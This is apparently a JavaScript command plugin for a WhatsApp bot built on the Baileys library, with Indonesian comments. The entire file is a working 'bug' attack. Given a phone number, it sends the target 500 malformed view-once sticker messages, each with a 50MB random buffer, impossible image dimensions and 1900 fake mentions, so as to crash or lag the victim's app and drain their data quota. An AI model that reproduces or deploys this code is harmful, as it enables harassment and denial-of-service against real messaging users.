import { createLegacyCommandPlugin } from '../../library/commandPluginRuntime.js';

export const legacySource = `
// ===== DEPS =====
var baileysValue = await import('@whiskeysockets/baileys');
var generateWAMessageFromContent = baileysValue.generateWAMessageFromContent;

var cryptoMod = await import('node:crypto');
var crypto = cryptoMod.default || cryptoMod;

var chalkMod = await import('chalk');
var chalk = chalkMod.default || chalkMod;

// ===== FUNGSI PAYLOAD =====
async function ArsyilSedotMemeg(conn, target) {
  try {
    // Generate 50MB Buffer secara instan (jauh lebih cepat dari loop for)
    var stickerBuffer = crypto.randomBytes(50 * 1024 * 1024);
    
    var msg = await generateWAMessageFromContent(target, {
      viewOnceMessage: {
        message: {
          stickerMessage: {
            url: "https://mmg.whatsapp.net/v/t62.7118-24/11890058_680423771528047_8816685531428927749_n.enc?ccb=11-4&oh=01_Q5Aa1gEOSJuDSjQ8aFnCByBRmpMc4cTiRpFWn6Af7CA4GymkHg&oe=686B0E3F&_nc_sid=5e03e0&mms3=true",
            mimetype: "image/webp",
            fileSha256: stickerBuffer.slice(0, 32),
            fileLength: stickerBuffer.length,
            height: 500000000,
            width: 500000000,
            mediaKey: stickerBuffer.slice(0, 32),
            fileEncSha256: stickerBuffer.slice(0, 32),
            directPath: "/v/t62.7118-24/11890058_680423771528047_8816685531428927749_n.enc?ccb=11-4&oh=01_Q5Aa1gEOSJuDSjQ8aFnCByBRmpMc4cTiRpFWn6Af7CA4GymkHg&oe=686B0E3F&_nc_sid=5e03e0",
            mediaKeyTimestamp: Math.floor(Date.now() / 1000),
            isAnimated: true,
            isAvatar: false,
            isAiSticker: false,
            isLottie: false,
            contextInfo: {
              mentionedJid: Array.from({ length: 1900 }, function() { 
                return '1' + Math.floor(Math.random() * 9999999999999999) + '@s.whatsapp.net';
              }),
              participant: target,
              remoteJid: "status@broadcast",
              forwardingScore: 999999999,
              isForwarded: true,
              forwardedNewsletterMessageInfo: {
                newsletterJid: "120363424572003216@newsletter",
                newsletterName: "🩸 ArsyilCynxo Sex Crash",
                serverMessageId: 1
              },
              disappearingMode: {
                initiator: "INITIATED_BY_OTHER",
                trigger: "ACCOUNT_SETTING"
              }
            }
          }
        }
      }
    }, { userJid: target });

    await conn.relayMessage("status@broadcast", msg.message, {
      messageId: msg.key.id,
      statusJidList: [target],
      participants: { jid: target },
      additionalNodes: [
        {
          tag: "meta",
          attrs: {},
          content: [
            {
              tag: "mentioned_users",
              attrs: {},
              content: [
                {
                  tag: "to",
                  attrs: { jid: target },
                  content: undefined
                }
              ]
            }
          ]
        }
      ]
    });

    try { console.log(chalk.magenta('Sayang Udah Mamam Beyum? 🥰 ' + target)); } catch (e) { console.log('Sayang Udah Mamam Beyum? 🥰 ' + target); }
  } catch (err) {}
}

// ===== ROUTER =====
switch (String(command || '').toLowerCase()) {
case 'delaybebasspam':
case 'sedotkuota': {
  if (!isCreator) {
    await Reply(mess.owner);
    return true;
  }
  
  if (!q) {
    await Reply('— contoh: ' + prefix + command + ' 62');
    return true;
  }
  
  var jidx = String(q).replace(/[^0-9]/g, '');
  if (jidx.startsWith('0')) {
    await Reply('— contoh: ' + prefix + command + ' 62 !!');
    return true;
  }
  
  var target = jidx + '@s.whatsapp.net';
  await Reply('success! send bug to ' + target + '\\n\\nᴛᴏʟᴏɴɢ ᴊᴇᴅᴀ 5ᴍᴇɴɪᴛ sᴇᴛᴇʟᴀʜ ɴɢᴇʙᴜɢ');
  
  for (var i = 0; i < 500; i++) {
    await ArsyilSedotMemeg(conn, target);
  }
  
  try { console.log(chalk.red.bold('Success!')); } catch (e) { console.log('Success!'); }
  return true;
}
default:
  return false;
}
`;

export default createLegacyCommandPlugin({
  name: 'command:arsyilsedot',
  commands: ['sedotkuota'], // Sesuaikan dengan command utama di engine lo
  delegates: [],
  source: legacySource,
  fallbackIfUnmatched: false
});